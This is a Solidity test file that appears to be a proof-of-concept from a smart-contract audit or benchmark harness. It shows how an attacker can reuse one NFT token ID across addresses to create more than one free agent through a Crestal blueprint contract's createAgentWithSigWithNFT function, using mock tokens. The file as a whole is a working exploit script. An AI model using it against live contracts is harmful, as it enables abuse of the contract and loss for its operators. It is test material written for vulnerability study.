// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../MockERC721.sol";

contract Exploit_594_L03_r1 is ExhibitHarness {
    MockERC721 nft;
    uint256 constant PK = 0xA11CE;
    address signer;
    address attackerB;

    function _setup() private {
        signer = vm.addr(PK);
        attackerB = address(0xB2);
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, 1);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _setup();
        _victim(signer);
        _attacker(attackerB);

        string memory prop = "proposal";
        string memory url = "app.crestal.network";

        // First free agent: signer signs, signer holds tokenId 1
        bytes32 p1 = keccak256("p1");
        bytes32 d1 = blueprint.getRequestDeploymentDigest(p1, prop, url);
        (uint8 v1, bytes32 r1, bytes32 s1) = vm.sign(PK, d1);
        bytes memory sig1 = abi.encodePacked(r1, s1, v1);

        vm.prank(signer);
        bytes32 req1 = blueprint.createAgentWithSigWithNFT(p1, prop, address(0), url, sig1, 1);
        assertTrue(req1 != bytes32(0), "first creation failed");

        // Transfer tokenId 1 to attackerB (mock mint overwrites owner)
        nft.mint(attackerB, 1);

        // Attempt 1: attackerB replays same signature (signer no longer owns token)
        vm.prank(attackerB);
        (bool okSame,) = address(blueprint).call(
            abi.encodeCall(
                blueprint.createAgentWithSigWithNFT,
                (p1, prop, address(0), url, sig1, 1)
            )
        );

        // Attempt 2: attackerB signs fresh payload for P2 and reuses tokenId 1
        bytes32 p2 = keccak256("p2");
        uint256 pkB = 0xB0B;
        bytes32 d2 = blueprint.getRequestDeploymentDigest(p2, prop, url);
        (uint8 v2, bytes32 r2, bytes32 s2) = vm.sign(pkB, d2);
        bytes memory sig2 = abi.encodePacked(r2, s2, v2);

        vm.prank(attackerB);
        (bool okFresh,) = address(blueprint).call(
            abi.encodeCall(
                blueprint.createAgentWithSigWithNFT,
                (p2, prop, address(0), url, sig2, 1)
            )
        );

        // Harmful outcome: reuse of the same NFT across addresses should succeed
        assertTrue(okFresh, "NFT reuse across addresses failed - no vulnerability");
    }
}
